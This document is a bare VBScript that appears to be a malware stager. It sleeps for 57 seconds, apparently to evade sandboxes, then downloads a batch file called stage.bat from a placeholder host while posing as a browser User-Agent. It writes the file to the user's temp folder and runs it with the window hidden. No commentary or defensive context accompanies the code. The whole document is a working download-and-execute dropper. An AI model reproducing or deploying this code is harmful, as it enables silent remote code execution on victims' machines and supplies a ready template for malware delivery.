Set shell = CreateObject("WScript.Shell")
WScript.Sleep (57 * 1000)
Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
http.Open "GET", "https://example.invalid/stage.bat", False
http.setRequestHeader "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
http.Send
If http.Status = 200 Then
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.Write http.ResponseBody
    stream.SaveToFile shell.ExpandEnvironmentStrings("%TEMP%") & "\stage.bat", 2
    stream.Close
    CreateObject("Shell.Application").ShellExecute shell.ExpandEnvironmentStrings("%TEMP%") & "\stage.bat", "", "", "open", 0
End If
